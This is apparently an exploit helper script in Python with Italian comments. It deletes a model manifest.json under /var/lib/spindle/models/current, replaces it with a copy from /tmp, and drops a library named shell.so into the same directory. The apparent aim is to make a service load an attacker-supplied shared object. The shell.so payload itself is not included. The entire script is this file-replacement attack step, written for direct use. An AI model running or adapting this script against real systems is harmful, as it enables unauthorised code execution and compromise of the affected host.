import os
import shutil

def main():
    # percorso del file "manifest.json"
    cartella_manifest="/var/lib/spindle/models/current"

    # nome del file
    file_manifest="manifest.json"

    # unisione tra il percorso e il nome del file
    percorso_completo_manifest=os.path.join(cartella_manifest,file_manifest)

    # rimuove il file "manifest.json"
    print("[*] rimozione vecchio file 'manifest.json'...")
    try:
        os.remove(percorso_completo_manifest)
        print("[+] file rimosso correttamente")
        
    except Exception as e:
        print(f"[X] ERRORE NELLA RIMOZIOE: {e}")

    # cartella del nuovo manifest
    cartella_tmp="/tmp"
    percorso_nuovo_manifest=f"{cartella_tmp}/{file_manifest}"

    destinazione_completa_nuovo_manifest=f"{cartella_manifest}/{file_manifest}"

    # copia il nuovo manifest nella cartella in cui era quello precedente
    print("[*] copia nuovo file 'manifest.json'...")
    try:
        shutil.copyfile(percorso_nuovo_manifest,destinazione_completa_nuovo_manifest)
        print("[+] file copiato correttamente")

    except Exception as e:
        print(f"[X] ERRORE NELLA COPIA: {e}")

    # copia della libreria
    file_shell="shell.so"
    cartella_shell=f"{cartella_tmp}/{file_shell}"
    destinazione_completa_shell=f"{cartella_manifest}/{file_shell}"
    print("[*] copia file 'shell.so'...")
    try:
        shutil.copyfile(cartella_shell,destinazione_completa_shell)
        print("[+] file copiato correttamente")
    
    except Exception as e:
        print(f"[X] ERRORE NELLA COPIA: {e}")

if __name__=="__main__":
    main()